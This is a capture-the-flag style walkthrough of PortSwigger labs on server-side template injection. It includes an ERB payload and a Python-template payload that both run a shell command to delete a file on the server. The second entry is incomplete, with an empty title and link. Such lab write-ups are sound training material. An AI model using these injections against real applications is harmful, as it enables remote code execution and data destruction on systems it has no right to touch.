<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic):<br>Basic server-side template injection

</summary>

- Solution

    1. View products, notice first product displays, `Unfortunately this product is out of stock`.
    2. Notice also the URL reflects that, `https://uuid.web-security-academy.net/?message=Unfortunately%20this%20product%20is%20out%20of%20stock`.
    3. Since lab description says it's an ERB template, payloads can be found in [HackTricks ERB (Ruby) section](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection#erb-ruby).
    4. After testing with `<%= 7*7 %> = 49`, RCE can be achieved deleting `morale.txt` file like so.
        ```
        https://uuid.web-security-academy.net/?message=<%= system("rm morale.txt") %>
        ```

</details>

<details>
<summary>

### Practitioner [lab]():<br>

</summary>

- Solution

    1. {{__import__('os').popen('rm morale.txt').read()}}

</details>
